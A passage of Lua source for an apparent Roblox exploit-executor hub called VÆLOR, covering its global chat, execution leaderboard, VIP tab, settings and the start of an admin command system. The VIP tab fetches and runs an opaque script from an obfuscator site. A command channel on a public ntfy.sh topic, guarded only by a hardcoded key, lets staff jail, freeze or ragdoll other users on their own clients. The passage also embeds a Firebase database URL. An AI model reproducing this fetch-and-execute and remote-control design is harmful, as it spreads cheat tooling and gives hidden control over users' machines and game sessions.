			local leftE = EVERYONE_COOLDOWN - (os.clock() - everyoneLast)
			if leftE > 0 then
				error("@everyone cooldown: wait " .. math.ceil(leftE) .. "s")
			end
			everyoneLast = os.clock()
		end

		local nonce = LocalPlayer.UserId .. "-" .. math.random(100000, 999999) .. "-" .. os.time()
		seen[nonce] = true
		local rank = Library.GetCardTitle(LocalPlayer.Name)
		local rp
		if replyTo then
			rp = { id = replyTo.id, name = string.sub(replyTo.name, 1, 30), t = string.sub(replyTo.text, 1, 60) }
			replyTo = nil
			refreshCtx()
		end
		local vipNc, vipTi
		if Library.HasVipPerks and Library.HasVipPerks() then
			vipNc = myNameColor ~= "" and myNameColor or nil
			vipTi = myTitle ~= "" and myTitle or nil
		end
		log:AddMessage(rank == "VÆLOR USER" and "" or rank, LocalPlayer.DisplayName, LocalPlayer.Name, text, true, { id = nonce, reply = rp, nameColor = vipNc, title = vipTi })
		if input then
			input:SetText("")
		end

		task.spawn(function()
			pcall(httpRequest, {
				Url = CHAT_URL,
				Method = "POST",
				Headers = { ["Content-Type"] = "text/plain" },
				Body = InfoHttp:JSONEncode({
					n = nonce,
					uid = LocalPlayer.UserId,
					name = LocalPlayer.Name,
					display = LocalPlayer.DisplayName,
					msg = text,
					rp = rp,
					nc = vipNc,
					ti = vipTi,
				}),
			})
		end)
		task.spawn(askBot, text, LocalPlayer.DisplayName, nonce, LocalPlayer.Name)
	end

	ctxPara = chatTab:CreateParagraph({ Text = "Swipe a message right = reply  •  Hold a message = reply / edit / copy", TextSize = 11 })
	refreshCtx = function()
		pcall(function()
			if editing then
				ctxPara:SetText("✏️ Editing your message - change the text and press Send", Loader.Theme.Warning)
			elseif replyTo then
				ctxPara:SetText("↪ Replying to @" .. replyTo.name .. ": " .. string.sub(replyTo.text, 1, 40), Loader.Theme.Success)
			else
				ctxPara:SetText("Swipe a message right = reply  •  Hold a message = reply / edit / copy", Loader.Theme.SubText)
			end
		end)
	end
	log.OnReply = function(rec)
		editing = nil
		replyTo = { id = rec.id, name = rec.username, text = rec.text }
		refreshCtx()
	end
	local rxLast = 0
	log.OnReact = function(rec, emoji)
		if not (Library.HasVipPerks and Library.HasVipPerks()) then
			vipNote("Reactions are VIP only. Join the Discord to get VIP.", "Warning")
			return
		end
		if not httpRequest or Library.MutedSet[string.lower(LocalPlayer.Name)] or os.clock() - rxLast < 1 then
			return
		end
		rxLast = os.clock()
		local final = log:SetReaction(rec.id, LocalPlayer.Name, emoji, false)
		local nonce = LocalPlayer.UserId .. "-" .. math.random(100000, 999999) .. "-" .. os.time()
		seen[nonce] = true
		task.spawn(pcall, httpRequest, {
			Url = CHAT_URL,
			Method = "POST",
			Headers = { ["Content-Type"] = "text/plain" },
			Body = InfoHttp:JSONEncode({
				n = nonce,
				uid = LocalPlayer.UserId,
				name = LocalPlayer.Name,
				display = LocalPlayer.DisplayName,
				msg = final ~= "" and final or "-",
				rx = { id = rec.id, e = final },
			}),
		})
	end
	log.OnBio = function(rec)
		task.spawn(showBio, rec.username, false)
	end
	log.OnEdit = function(rec)
		replyTo = nil
		editing = rec
		if input then
			input:SetText(rec.text)
		end
		refreshCtx()
	end

	input = chatTab:CreateTextbox({
		Name = "Message",
		Placeholder = "Type a message...",
		Callback = function(text, enterPressed)
			if enterPressed then
				sendMessage(text)
			end
		end,
	})

	local typingLast = 0
	pcall(function()
		local tb = input.Instance:FindFirstChildWhichIsA("TextBox", true)
		if not tb then
			return
		end
		tb:GetPropertyChangedSignal("Text"):Connect(function()
			local txt = tb.Text
			if #txt < 2 or string.sub(txt, 1, 1) == "/" or editing or not httpRequest then
				return
			end
			if os.clock() - typingLast < 5 or Library.MutedSet[string.lower(LocalPlayer.Name)] then
				return
			end
			typingLast = os.clock()
			local nonce = LocalPlayer.UserId .. "-" .. math.random(100000, 999999) .. "-" .. os.time()
			seen[nonce] = true
			task.spawn(pcall, httpRequest, {
				Url = CHAT_URL,
				Method = "POST",
				Headers = { ["Content-Type"] = "text/plain" },
				Body = InfoHttp:JSONEncode({
					n = nonce,
					uid = LocalPlayer.UserId,
					name = LocalPlayer.Name,
					display = LocalPlayer.DisplayName,
					ty = true,
				}),
			})
		end)
	end)

	chatTab:CreateButton({
		Name = "Send",
		ButtonText = "Send",
		Callback = function()
			sendMessage(input:GetText())
		end,
	})

	chatTab:CreateButton({
		Name = "Cancel reply / edit",
		ButtonText = "Cancel",
		Callback = function()
			replyTo, editing = nil, nil
			if input then
				input:SetText("")
			end
			refreshCtx()
		end,
	})

	chatTab:CreateToggle({
		Name = "Chat Sounds",
		Description = "Sound on mention, VIP join and reaction on your message",
		Default = true,
		Flag = "chatSounds",
		Callback = function(on)
			chatSoundsOn = on == true
		end,
	})

	-- (AI Bot on/off toggle removed for EVERYONE: the bot is always on and its replies are shown to all users)

	-- Polling -----------------------------------------------------------------------------------
	-- TYPING INDICATOR: shown in the "Online" status line of the chat -------------------------------
	local typingUsers = {}
	local function typingSuffix()
		local names, now = {}, os.clock()
		for k, v in pairs(typingUsers) do
			if v.exp < now then
				typingUsers[k] = nil
			else
				table.insert(names, v.name)
			end
		end
		table.sort(names)
		if #names == 0 then
			return ""
		elseif #names == 1 then
			return "  •  ✍️ " .. names[1] .. " is typing..."
		elseif #names == 2 then
			return "  •  ✍️ " .. names[1] .. ", " .. names[2] .. " are typing..."
		end
		return "  •  ✍️ " .. #names .. " people are typing..."
	end

	local function noteTyping(uname, display)
		local key = string.lower(uname)
		if key == string.lower(LocalPlayer.Name) or Library.MutedSet[key] then
			return
		end
		typingUsers[key] = { name = string.sub(tostring(display or uname), 1, 24), exp = os.clock() + 6 }
		pcall(function()
			chatStat:SetValue("Online" .. typingSuffix(), InfoTheme.Success)
		end)
	end

	local function pollChat()
		if os.clock() < getgenv().__VAELOR_NTFY.pauseUntil then return end
		local ok, res = pcall(httpRequest, {
			Url = CHAT_URL .. "/json?poll=1&since=" .. tostring(sinceTime),
			Method = "GET",
		})
		if ok and type(res) == "table" and tonumber(res.StatusCode) == 429 then
			getgenv().__VAELOR_NTFY.pauseUntil = os.clock() + 20
			return
		end
		if not ok or type(res) ~= "table" or type(res.Body) ~= "string" then
			chatStat:SetValue("Offline (request failed)", InfoTheme.Warning)
			return
		end

		local count = 0
		for line in string.gmatch(res.Body, "[^\r\n]+") do
			local okLine, event = pcall(InfoHttp.JSONDecode, InfoHttp, line)
			if okLine and type(event) == "table" and event.event == "message" and type(event.message) == "string" then
				local t = tonumber(event.time) or 0
				if t > sinceTime then
					sinceTime = t
				end
				local okMsg, data = pcall(InfoHttp.JSONDecode, InfoHttp, event.message)
				if okMsg and type(data) == "table" and data.ty == true and type(data.msg) ~= "string" then
					-- "is typing" ping (older hub versions ignore it because it has no msg)
					local tid = tostring(data.n or event.id)
					if not seen[tid] then
						seen[tid] = true
						if os.time() - t < 8 then
							pcall(noteTyping, tostring(data.name or "?"), data.display)
						end
					end
				elseif okMsg and type(data) == "table" and type(data.msg) == "string" then
					local id = tostring(data.n or event.id)
					if not seen[id] then
						seen[id] = true
						local uname = string.sub(tostring(data.name or "?"), 1, 30)
						local rank = Library.GetCardTitle(uname)
						if type(data.edit) == "string" then
							pcall(log.EditMessage, log, data.edit, clean(data.msg), uname)
						elseif data.sys == "join" and rank ~= "OWNER" and rank ~= "ADMIN" and rank ~= "VIP" then
							-- normal user join notifications are hidden; OWNER / ADMIN / VIP are shown
						elseif not Library.MutedSet[string.lower(uname)] then
							local sysBuild = type(data.sys) == "string" and SYS_TEXT[data.sys]
							if sysBuild then
								local oldVipJoin = data.sys == "join" and rank == "VIP" and os.time() - t > 60
								if not oldVipJoin then
									log:AddSystem(sysBuild(uname))
									if data.sys == "join" and rank == "VIP" then
										Loader:Notify({
											Title = "👑 VIP joined",
											Content = string.sub(tostring(data.display or uname), 1, 40) .. " (@" .. uname .. ") joined VÆLOR",
											Type = "Info",
											Duration = 5,
											Force = true,
										})
										playChatSound("vip")
									end
								end
							elseif type(data.rx) == "table" then
								-- reaction from a VIP / staff user (not shown as a chat line)
								local e = data.rx.e
								if isVipRank(rank) and type(data.rx.id) == "string" and (e == "" or isReaction(e)) then
									local okR, fin, mine = pcall(log.SetReaction, log, data.rx.id, uname, e, true)
									if okR and mine and fin ~= "" and os.time() - t < 25 then
										playChatSound("pop")
									end
								end
							elseif type(data.vx) == "string" then
								-- VIP shout / confetti: only fresh events from VIP / staff
								if isVipRank(rank) and os.time() - t < 25 then
									pcall(showVx, data.vx, uname, string.sub(tostring(data.display or uname), 1, 40), clean(data.msg), false)
								end
							elseif data.bot == true and uname == AI_USER then
								-- bot replies are visible to every user
								log:AddMessage("BOT", AI_NAME, AI_USER, clean(data.msg), false, { id = id, reply = cleanRp(data.rp) })
							else
								local inDisplay = string.sub(tostring(data.display or uname), 1, 40)
								local inText = clean(data.msg)
								local pingMe, pingAll = false, false
								local mk = mentionKind(inText)
								if mk and os.time() - t < 25 then
									if mk == "me" and os.clock() - mentionRecv > 3 then
										pingMe = true
									elseif mk == "all" and isVipRank(rank) and os.clock() - mentionRecv > 60 then
										pingMe, pingAll = true, true
									end
									if pingMe then
										mentionRecv = os.clock()
									end
								end
								log:AddMessage(
									rank == "VÆLOR USER" and "" or rank,
									inDisplay,
									uname,
									inText,
									false,
									{
										id = id,
										reply = cleanRp(data.rp),
										nameColor = isVipRank(rank) and cleanHex(data.nc) or nil,
										title = isVipRank(rank) and cleanTitle(data.ti) or nil,
										mention = pingMe,
									}
								)
								if pingMe then
									playChatSound("ping")
									Loader:Notify({
										Title = "🔔 " .. inDisplay .. (pingAll and " pinged everyone" or " mentioned you"),
										Content = inText,
										Type = "Info",
										Duration = 6,
										Force = true,
									})
								end
							end
							count += 1
							if count % 5 == 0 then
								task.wait()
							end
						end
					end
				end
			end
		end
		chatStat:SetValue("Online" .. typingSuffix(), InfoTheme.Success)
	end

	task.spawn(function()
		if not httpRequest then
			chatStat:SetValue("Offline (executor has no HTTP)", InfoTheme.Warning)
			return
		end
		while chatActive and not Loader._destroyed do
			pcall(pollChat)
			task.wait(CHAT_POLL)
		end
	end)

	-- "OWNER / ADMIN JOINED THE SERVER‼️" once after execute (normal users send nothing)
	task.spawn(function()
		if not httpRequest then
			return
		end
		local myRank = Library.GetCardTitle(LocalPlayer.Name)
		if myRank ~= "OWNER" and myRank ~= "ADMIN" then
			return
		end
		task.wait(2)
		if chatActive and not Loader._destroyed then
			Library.PostSystem("join")
		end
	end)

	-- Every 5 minutes: "JOIN VÆLOR DISCORD SERVER TO GET VIP TITLE" from SERVER
	task.spawn(function()
		task.wait(5)
		while chatActive and not Loader._destroyed do
			log:AddSystem(PROMO_TEXT, "promo")
			for _ = 1, PROMO_EVERY do
				if not chatActive or Loader._destroyed then
					return
				end
				task.wait(1)
			end
		end
	end)

	Loader:AddCleanup(function()
		chatActive = false
	end)
end

--==================================================================================================
-- LEADERBOARD TAB: most executions THIS MONTH (resets monthly), same list for everyone (any server), refreshes every 5 minutes
-- Needs a free Firebase Realtime Database (see the steps in the chat). No server code to host.
--==================================================================================================
do
	local FIREBASE_URL = "https://vaelor-firebase-default-rtdb.asia-southeast1.firebasedatabase.app"
	local LB_REFRESH = 300 -- seconds (5 minutes)
	local LB_TOP = 50

	local lbTab = Loader:CreateTab("Leaderboard")
	local _, nowLabel = Library.MonthInfo(0)
	lbTab:CreateSection({ Text = "Monthly Champions" })
	local lbChamp = lbTab:CreateParagraph({ Text = "Loading last month's champions...", TextSize = 13 })
	lbTab:CreateSection({ Text = "Most Executions - " .. nowLabel })
	local lbStat = lbTab:CreateStat({ Name = "Status", Value = "Loading..." })
	local function updateChamps()
		local w = Library.ChampWinners or {}
		local icons = { "🥇", "🥈", "🥉" }
		local lines = {}
		for place = 1, 3 do
			if w[place] then
				table.insert(lines, string.format("%s %s  -  @%s", icons[place], w[place].label or "", w[place].name))
			end
		end
		local text
		if #lines == 0 then
			text = "No champions yet. At the end of every month the top 3 get a Gold / Silver / Bronze title + VIP access for the whole next month."
		else
			text = table.concat(lines, "\n") .. "\n\nChampions get VIP access until the end of this month. The leaderboard resets every month."
		end
		pcall(function() lbChamp:SetText(text) end)
	end
	Library.OnChampions = updateChamps
	task.defer(updateChamps)
	local lbCards = {}
	local lbActive = true
	local baseUrl = string.gsub(FIREBASE_URL, "/+$", "")

	local function lbSubmit()
		-- this month's counter (resets by itself every month: new month = new path)
		local monthKey = Library.MonthInfo(0)
		pcall(httpRequest, {
			Url = baseUrl .. "/leaderboard_monthly/" .. monthKey .. "/" .. LocalPlayer.UserId .. ".json",
			Method = "PATCH",
			Headers = { ["Content-Type"] = "application/json" },
			Body = InfoHttp:JSONEncode({
				name = LocalPlayer.Name,
				display = LocalPlayer.DisplayName,
				count = { [".sv"] = { increment = 1 } },
			}),
		})
		pcall(httpRequest, {
			Url = baseUrl .. "/leaderboard/" .. LocalPlayer.UserId .. ".json",
			Method = "PATCH",
			Headers = { ["Content-Type"] = "application/json" },
			Body = InfoHttp:JSONEncode({
				name = LocalPlayer.Name,
				display = LocalPlayer.DisplayName,
				count = { [".sv"] = { increment = 1 } }, -- +1 execution, counted by the database
			}),
		})
	end

	local function lbFetch()
		local ok, res = pcall(httpRequest, {
			Url = baseUrl .. "/leaderboard_monthly/" .. Library.MonthInfo(0) .. '.json?orderBy=%22count%22&limitToLast=' .. LB_TOP,
			Method = "GET",
		})
		if not ok or type(res) ~= "table" or type(res.Body) ~= "string" then
			lbStat:SetValue("Offline (request failed)", InfoTheme.Warning)
			return
		end
		local okJson, data = pcall(InfoHttp.JSONDecode, InfoHttp, res.Body)
		if not okJson or type(data) ~= "table" then
			lbStat:SetValue("Offline (bad response)", InfoTheme.Warning)
			return
		end

		local list = {}
		for uid, entry in pairs(data) do
			local id, count = tonumber(uid), type(entry) == "table" and tonumber(entry.count)
			if id and count then
				table.insert(list, {
					uid = id,
					count = count,
					name = string.sub(tostring(entry.name or "?"), 1, 30),
					display = string.sub(tostring(entry.display or entry.name or "?"), 1, 40),
				})
			end
		end
		table.sort(list, function(a, b)
			return a.count > b.count
		end)

		for _, card in ipairs(lbCards) do
			card.Remove()
		end
		table.clear(lbCards)
		local RANK_COLORS = {
			[1] = Color3.fromRGB(255, 200, 40), -- Gold
			[2] = Color3.fromRGB(200, 205, 215), -- Silver
			[3] = Color3.fromRGB(190, 115, 50), -- Brown / Bronze
		}
		for rank, entry in ipairs(list) do
			if rank > LB_TOP or Loader._destroyed then
				break
			end
			local card = lbTab:CreateUserCard({
				Title = string.format("#%d  •  %d EXECUTIONS", rank, entry.count),
				Color = RANK_COLORS[rank],
				DisplayName = entry.display,
				Username = entry.name,
				Image = "rbxthumb://type=AvatarHeadShot&id=" .. entry.uid .. "&w=150&h=150",
			})
			if card then
				table.insert(lbCards, card)
			end
			if rank % 5 == 0 then
				task.wait() -- spread over frames (no lag spike)
			end
		end
		lbStat:SetValue("Updated • refreshes every 5 min • resets monthly", InfoTheme.Success)
	end

	task.spawn(function()
		if baseUrl == "" then
			lbStat:SetValue("Not set up (add FIREBASE_URL)", InfoTheme.Warning)
			return
		end
		if not httpRequest then
			lbStat:SetValue("Offline (executor has no HTTP)", InfoTheme.Warning)
			return
		end
		lbSubmit()
		while lbActive and not Loader._destroyed do
			pcall(lbFetch)
			for _ = 1, LB_REFRESH do
				if not lbActive or Loader._destroyed then
					return
				end
				task.wait(1)
			end
		end
	end)

	Loader:AddCleanup(function()
		lbActive = false
	end)
end

--==================================================================================================
-- SETTINGS TAB
--==================================================================================================
--==================================================================================================
-- VIP TAB + VIP PERKS (VIP / OWNER / ADMIN only)
-- Add your exclusive scripts to VIP_SCRIPTS below. Everyone sees the tab (so they know what VIP gives),
-- but only VIP / OWNER / ADMIN can run the scripts or pick the VIP themes.
--==================================================================================================
do
	local VIP_SCRIPTS = {
		-- { Name = "Script name", Description = "What it does", Url = "https://raw.githubusercontent.com/.../script.lua" },
		{ Name = "TPT Panel", Description = "VIP exclusive panel", Url = "https://obfuscatorhub.lol/api/tptpanel" },
	}

	Library.VipThemes = { Blue = true, Green = true, Pink = true, Gold = true, Cyan = true, Sunset = true, Lime = true, Midnight = true }

	function Library.HasVipPerks()
		local t = Library.GetCardTitle(game:GetService("Players").LocalPlayer.Name)
		return t == "OWNER" or t == "ADMIN" or t == "VIP" -- VERIFIED / PREMIUM = normal user perks
	end

	local VipTab = Loader:CreateTab("VIP")

	VipTab:CreateSection({ Text = "VIP Status" })
	local vipStatus = VipTab:CreateStat({ Name = "Your status", Value = "Checking..." })
	local vipBanner = VipTab:CreateParagraph({ Text = "Checking your VIP status...", TextSize = 13 })
	VipTab:CreateButton({
		Name = "Join Discord / Giveaway",
		Description = "Copies the Discord invite - VIP is given on the Discord server (giveaways give PREMIUM)",
		ButtonText = "Copy",
		Callback = function()
			if setclipboard then
				pcall(setclipboard, DISCORD_LINK)
			end
			Loader:Notify({ Title = "Discord", Content = "Invite copied: " .. DISCORD_LINK, Type = "Success", Duration = 4, Force = true })
		end,
	})
	VipTab:CreateParagraph({
		Text = "VIP perks:\n• 👑 VIP badge + hot pink name in Global Chat\n• Half chat cooldown\n• VIP-only themes (Settings > Theme): Blue, Green, Pink, Gold, Cyan, Sunset, Lime, Midnight\n• VIP chat commands: name color + title, /shout, /confetti, /bio (type /vhelp in Global Chat)\n• @everyone ping + emoji reactions on messages\n• 👑 join alert when you enter the server\n• Exclusive scripts (below)\n• Hot pink nametag + join notification line\n\nGet VIP from the Discord server (giveaways give the PREMIUM title).",
		TextSize = 12,
	})

	VipTab:CreateSection({ Text = "VIP Commands" })
	VipTab:CreateParagraph({
		Text = "Type these in the Global Chat tab (chat box). VIP / OWNER / ADMIN only.\n\n/color <name|#hex|off>\n   Your name color in Global Chat. Colors: red, blue, green, purple, pink, gold, cyan, orange, white. Example: /color gold or /color #FF8800\n\n/title <text|off>\n   A custom tag next to your name (max 12 characters). Example: /title Legend\n\n/shout <text>\n   Shows your message on every hub user's screen.\n\n/confetti\n   Confetti effect on every hub user's screen.\n   (/shout and /confetti share a 60 second cooldown)\n\n/bio <text|off>\n   Saves a short bio (max 80 characters). Others read it with the BIO button on your messages. /bio alone shows your bio.\n\n/me <text>\n   Action message, like: * YourName waves\n\n/vhelp\n   Shows the command list in a popup.\n\nExtra chat perks:\n• @name pings that person, @everyone pings all (once every 5 minutes)\n• Hold a message to react with 👍 🔥 😂 ❤️",
		TextSize = 12,
	})

	VipTab:CreateSection({ Text = "Exclusive Scripts" })
	if #VIP_SCRIPTS == 0 then
		VipTab:CreateParagraph({ Text = "New VIP scripts are coming soon.", TextSize = 12 })
	end
	for _, entry in ipairs(VIP_SCRIPTS) do
		VipTab:CreateScript({
			Name = "👑 " .. tostring(entry.Name),
			Description = tostring(entry.Description or "VIP only"),
			Callback = function()
				if not Library.HasVipPerks() then
					Loader:Notify({
						Title = "VIP only",
						Content = "This script is for VIP members. Join the Discord to get VIP.",
						Type = "Warning",
						Duration = 4,
						Force = true,
					})
					return
				end
				RunUrl(entry.Url)
			end,
		})
	end

	task.spawn(function()
		while not Loader._destroyed do
			local rank = Library.GetCardTitle(game:GetService("Players").LocalPlayer.Name)
			if rank == "VIP" then
				vipStatus:SetValue("VIP 👑 (all perks unlocked)", Loader.Theme.Success)
				pcall(function() vipBanner:SetText("✅ VIP unlocked - exclusive scripts and Blue / Green / Purple themes are yours.", Loader.Theme.Success) end)
			elseif rank == "OWNER" or rank == "ADMIN" then
				vipStatus:SetValue(rank .. " (all perks unlocked)", Loader.Theme.Success)
				pcall(function() vipBanner:SetText("✅ " .. rank .. " - all VIP perks unlocked.", Loader.Theme.Success) end)
			else
				vipStatus:SetValue("Locked 🔒 (not VIP)", Loader.Theme.Warning)
				pcall(function() vipBanner:SetText("🔒 VIP ONLY\nJoin the Discord to unlock exclusive scripts and VIP themes.", Loader.Theme.Warning) end)
			end
			task.wait(3)
		end
	end)
end

local Settings = Loader:CreateTab("Settings")

-- Put the Inbox tab right before Settings (Settings moves one slot to the right, later tabs stay after it)
do
	local inboxTab
	for _, t in ipairs(Loader.Tabs) do
		if t.Name == "Inbox" and not t.Id then
			inboxTab = t
			break
		end
	end
	if inboxTab and inboxTab ~= Settings then
		inboxTab._order = Settings._order
		inboxTab.Button.LayoutOrder = inboxTab._order
		Loader._tabCounter += 1
		Settings._order = Loader._tabCounter
		Settings.Button.LayoutOrder = Settings._order
	end
end

Settings:CreateSection({ Text = "Interface" })

Settings:CreateSlider({
	Name = "UI Scale",
	Min = 0.7,
	Max = 1.2,
	Step = 0.05,
	Default = 1,
	Decimals = 2,
	Suffix = "x",
	Flag = "uiScale",
	OnRelease = true, -- applied when you let go, so the slider does not move under your finger
	Callback = function(value)
		Loader:SetUIScale(value)
	end,
})

Settings:CreateKeybind({
	Name = "Toggle Key",
	Description = "Show / hide the hub (keyboard)",
	Flag = "toggleKey",
	Default = "RightShift",
	Callback = function(key)
		Loader:Notify({ Title = "Toggle Key", Content = "Set to " .. key, Type = "Success", Duration = 2.5 })
	end,
})

Settings._lastTheme = Config:Get("themeV2", "Purple")
Settings.ThemeDropdown = Settings:CreateDropdown({
	Name = "Theme",
	Options = { "Purple", "Red", "Blue", "Green", "Pink", "Gold", "Cyan", "Sunset", "Lime", "Midnight" },
	Default = "Purple",
	Flag = "themeV2",
	Callback = function(value)
		-- Blue / Green / Pink / Gold / Cyan / Sunset / Lime / Midnight are VIP-only (VIP, OWNER, ADMIN)
		if Library.VipThemes[value] and not Library.HasVipPerks() then
			Loader:Notify({ Title = "VIP theme", Content = value .. " is a VIP-only theme. Join the Discord to get VIP.", Type = "Warning", Duration = 4, Force = true })
			Settings.ThemeDropdown:SetValue(Settings._lastTheme or "Purple", true)
			return
		end
		Settings._lastTheme = value
		Loader:Notify({ Title = "Theme", Content = value .. " saved. Re-execute the script to apply it.", Type = "Info", Duration = 4, Force = true })
	end,
})

-- If a VIP theme is saved but the user is no longer VIP, go back to Purple (runs after the VIP list loads)
Library.EnforceVipTheme = function()
	local current = Config:Get("themeV2", "Purple")
	if Library.VipThemes[current] and not Library.HasVipPerks() then
		Settings._lastTheme = "Purple"
		pcall(function()
			Settings.ThemeDropdown:SetValue("Purple", true)
		end)
		Loader:Notify({ Title = "VIP theme", Content = "You are not VIP anymore, so the " .. current .. " theme was reset to Purple (applies on next execute).", Type = "Warning", Duration = 6, Force = true })
	end
end

Settings:CreateSection({ Text = "Behavior" })

Settings:CreateToggle({
	Name = "Notifications",
	Description = "Info & success pop-ups (errors always show)",
	Flag = "notifications",
	Default = true,
})

Settings:CreateToggle({
	Name = "Auto-minimize after run",
	Description = "Minimizes the hub after a script runs",
	Flag = "autoMinimize",
	Default = true,
})

Settings:CreateToggle({
	Name = "Copy Discord on load",
	Description = "Copies the invite link when the hub loads",
	Flag = "copyDiscord",
	Default = true,
})

Settings:CreateToggle({
	Name = "Remember last tab",
	Description = "Opens the tab you used last instead of Info",
	Flag = "rememberTab",
	Default = false,
})

Settings:CreateSection({ Text = "Hub" })

Settings:CreateStat({ Name = "Version", Value = HUB_VERSION })

local function checkForUpdates(manual)
	if VERSION_URL == "" then
		if manual then
			error("No version link set yet. Put a raw text link in VERSION_URL.")
		end
		return
	end
	local ok, body = pcall(function()
		return game:HttpGet(VERSION_URL)
	end)
	if not ok then
		if manual then
			error("Could not reach the version file.")
		end
		return
	end
	local latest = string.match(tostring(body), "^%s*(.-)%s*$")
	if latest == "" then
		return
	end
	if latest ~= HUB_VERSION then
		Loader:Log("Update available: " .. latest, "Warning")
		Loader:Notify({ Title = "Update available", Content = "Latest: " .. latest .. " (you have " .. HUB_VERSION .. ")", Type = "Warning", Duration = 8 })
	elseif manual then
		Loader:Notify({ Title = "Updates", Content = "You are on the latest version.", Type = "Success", Duration = 3, Force = true })
	end
end

Settings:CreateButton({
	Name = "Check for Updates",
	Description = "Compares your version with the latest one",
	ButtonText = "Check",
	Callback = function()
		checkForUpdates(true)
	end,
})

Settings:CreateButton({
	Name = "Reset Settings",
	Description = "Clears ALL settings, favorites and saved spots",
	ButtonText = "Reset",
	Callback = function()
		Config:Reset()
		Loader:Log("Settings reset", "Warning")
		Loader:Notify({ Title = "Settings", Content = "Everything was reset. Re-execute the script to apply.", Type = "Warning", Duration = 5 })
	end,
})

--==================================================================================================
-- ADMIN COMMANDS: announcement, call users, VIP title, giveaway, command line
-- Everyone running the hub RECEIVES commands; only OWNER / ADMIN get the "Admin" tab to SEND them.
-- Live commands go through a public ntfy.sh topic. The VIP list is saved in your Firebase
-- (path /vip) so it stays forever and works in every server.
--==================================================================================================
;(function() -- own function = own 200-local limit (fixes 'Out of local registers')
	local CMD_URL = "https://ntfy.sh/vaelor-hub-admin-cmd-v1" -- change the name to make it yours
	local CMD_KEY = "VXONTOP_2026" -- commands without this key are ignored
	local FB_URL = "https://vaelor-firebase-default-rtdb.asia-southeast1.firebasedatabase.app"
	local CMD_POLL = 5 -- seconds between checks (fallback when WebSocket is unavailable)
	local VIP_REFRESH = 60 -- seconds between VIP list refreshes
	local CMD_COOLDOWN = 5 -- seconds between ANY two commands/features you use
	local CD = { nuke = 60, announce = 60, byKey = {}, lastCmdAt = 0 } -- /nuke and /announce: once every 60 seconds
	local PROTECT_OWNER_BAN = true -- true = the OWNER account cannot be banned (prevents a permanent lock-out). All other commands work staff <-> staff.
	local CMD_MAX_TEXT = 200
	local ANNOUNCE_TIME = 15 -- FIXED: an announcement always stays 15 seconds (cannot be changed)
	local CALL_TIMEOUT = 30 -- seconds a call stays before it expires
	local MAX_CARDS = 4 -- popups on screen at once (extra ones are ignored = anti spam)

	local theme = Loader.Theme
	local myRank = Library.GetCardTitle(LocalPlayer.Name)
	local isStaff = myRank == "OWNER" or myRank == "ADMIN"
	-- ADMIN: a player command every 4 seconds, an effect every 10 seconds (OWNER keeps 5 seconds between commands)
	local FX_COOLDOWN = myRank == "ADMIN" and 10 or nil
	if myRank == "ADMIN" then
		CMD_COOLDOWN = 4
	end
	local myLower = string.lower(LocalPlayer.Name)
	local fbBase = string.gsub(FB_URL, "/+$", "")

	local cmdActive = true
	local seen = {}
	local firstPoll = true
	local sinceValue = "10m"
	local lastSend = 0
	local myCalls = {}
	local myGiveaways = {}
	local myPolls = {}
	local freezeToken = 0
	local ragToken = 0
	local ragStore = nil
	-- JAIL: a red cage around the jailed player. EVERY hub user in the same server sees it (visual only);
	-- only the jailed player's own client gets the solid walls and is pulled back if they leave.
	local cages = {}
	local cageTokens = {}

	local function clearCage(lname)
		local c = cages[lname]
		cages[lname] = nil
		if c then
			if c.conn then
				c.conn:Disconnect()
			end
			if c.folder then
				c.folder:Destroy()
			end
		end
	end

	local function stopCage(lname)
		cageTokens[lname] = (cageTokens[lname] or 0) + 1
		clearCage(lname)
	end

	local function findPlayerByName(lname)
		for _, plr in ipairs(InfoPlayers:GetPlayers()) do
			if string.lower(plr.Name) == lname then
				return plr
			end
		end
		return nil
	end

	local function startCage(lname, pos, collide, enforce, sec, onDone)
		clearCage(lname)
		cageTokens[lname] = (cageTokens[lname] or 0) + 1
		local mine = cageTokens[lname]

		local folder = Instance.new("Folder")
		folder.Name = "VaelorJail"
		folder.Parent = workspace

		local function wall(size, offset)
			local part = Instance.new("Part")
			part.Anchored = true
			part.CanCollide = collide
			part.CanTouch = false
			part.CanQuery = false
			part.Size = size
			part.Position = pos + offset
			part.Color = Color3.fromRGB(255, 60, 70)
			part.Material = Enum.Material.Neon
			part.Transparency = 0.45
			part.Parent = folder
		end
		-- inner room: 10 x 10 x 10 studs around the player
		wall(Vector3.new(12, 1, 12), Vector3.new(0, -4, 0)) -- floor
		wall(Vector3.new(12, 1, 12), Vector3.new(0, 7, 0)) -- ceiling
		wall(Vector3.new(12, 10, 1), Vector3.new(0, 1.5, 5.5))
		wall(Vector3.new(12, 10, 1), Vector3.new(0, 1.5, -5.5))
		wall(Vector3.new(1, 10, 12), Vector3.new(5.5, 1.5, 0))
		wall(Vector3.new(1, 10, 12), Vector3.new(-5.5, 1.5, 0))

		local conn
		if enforce then
			conn = game:GetService("RunService").Heartbeat:Connect(function()
				local r = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
				if r and (r.Position - pos).Magnitude > 6 then
					r.AssemblyLinearVelocity = Vector3.zero
					r.CFrame = CFrame.new(pos)
				end
			end)
		end
		cages[lname] = { folder = folder, conn = conn }

		task.delay(sec, function()
			if cageTokens[lname] == mine then
				clearCage(lname)
				if onDone then
					onDone()
				end
			end
		end)
	end

	Loader:AddCleanup(function()
		for name in pairs(cages) do
			clearCage(name)
		end
	end)

	-- Client side ragdoll: joints become ball sockets for a while, then everything is restored
	local function setRagdoll(on)
		local char = LocalPlayer.Character
		local hum = char and char:FindFirstChildOfClass("Humanoid")
		if on then
			if not hum or ragStore then
				return
			end
			ragStore = {}
			hum.PlatformStand = true
			hum:ChangeState(Enum.HumanoidStateType.Physics)
			for _, m in ipairs(char:GetDescendants()) do
				if m:IsA("Motor6D") and m.Part0 and m.Part1 and m.Name ~= "RootJoint" and m.Name ~= "Root" then
					local a0 = Instance.new("Attachment")
					a0.CFrame = m.C0
					a0.Parent = m.Part0
					local a1 = Instance.new("Attachment")
					a1.CFrame = m.C1
					a1.Parent = m.Part1
					local ball = Instance.new("BallSocketConstraint")
					ball.Attachment0 = a0
					ball.Attachment1 = a1
					ball.LimitsEnabled = true
					ball.TwistLimitsEnabled = true
					ball.UpperAngle = 80
					ball.TwistLowerAngle = -45
					ball.TwistUpperAngle = 45
					ball.Parent = m.Part0
					m.Enabled = false
					table.insert(ragStore, { m, a0, a1, ball })
				end
			end
			local root = char:FindFirstChild("HumanoidRootPart")
			if root then
				root.AssemblyLinearVelocity = root.AssemblyLinearVelocity + Vector3.new(0, 25, 0)
			end
		else
